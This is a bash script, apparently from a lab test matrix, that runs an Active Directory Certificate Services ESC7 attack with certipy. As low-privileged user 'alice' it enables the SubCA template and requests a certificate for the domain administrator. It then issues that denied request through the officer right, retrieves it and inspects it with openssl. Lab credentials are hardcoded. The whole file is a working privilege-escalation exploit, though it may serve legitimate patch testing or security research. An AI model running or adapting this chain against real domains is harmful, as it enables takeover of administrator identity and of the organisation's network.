#!/bin/bash
# 18a-707.sh - ESC7 SubCA chain on the patched pair, CA side: enable SubCA,
# denied request, issue, retrieve. Runs on Kali in /tmp/pfin.
set -u
export PATH=$HOME/.local/bin:$HOME/cep/bin:$PATH; unset KRB5CCNAME
D=10.0.0.10; T=10.0.0.11
A=(-u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip $D -ns $D)
say() { printf '\n[%s] ==== %s ====\n' "$(date +%H:%M:%S)" "$*"; }

say "0 enumeration: is ESC7 present on this patched pair"
certipy find "${A[@]}" -vulnerable -stdout 2>&1 | grep -E "ESC7|ManageCa|ManageCertificates" | tee enum.txt

say "1 enable the unpublished SubCA template as alice"
certipy ca "${A[@]}" -ca LAB-CA01-CA -enable-template SubCA 2>&1 | tee ca-enable.txt

say "2 SubCA request (expected 4888 denial)"
printf 'y\n' | certipy req "${A[@]}" -target $T -ca LAB-CA01-CA -template SubCA \
  -upn administrator@lab.local -out subca-req 2>&1 | tee req.txt
RID=$(grep -o 'Request ID is [0-9]*' req.txt | awk '{print $NF}')
echo "RID=$RID" | tee rid.txt
[ -n "$RID" ] || { echo "NO_REQUEST_ID"; exit 1; }

say "3 issue the denied request (officer right)"
certipy ca "${A[@]}" -ca LAB-CA01-CA -issue-request "$RID" 2>&1 | tee issue.txt

say "4 retrieve"
printf 'y\n' | certipy req "${A[@]}" -target $T -ca LAB-CA01-CA -retrieve "$RID" \
  -out subca 2>&1 | tee retrieve.txt

say "5 SubCA certificate shape"
openssl pkcs12 -in subca.pfx -passin pass: -nokeys -legacy 2>/dev/null \
  | openssl x509 -noout -subject -issuer -serial 2>&1 | tee subca-shape.txt
openssl pkcs12 -in subca.pfx -passin pass: -nokeys -legacy 2>/dev/null \
  | openssl x509 -noout -text 2>/dev/null | sed -n '/X509v3 extensions/,/Signature Algorithm/p' | tee -a subca-shape.txt
openssl pkcs12 -in subca.pfx -passin pass: -nokeys -legacy 2>/dev/null \
  | openssl x509 -outform PEM > subca.crt

echo "RESULT: ROW18_CHAIN_DONE"
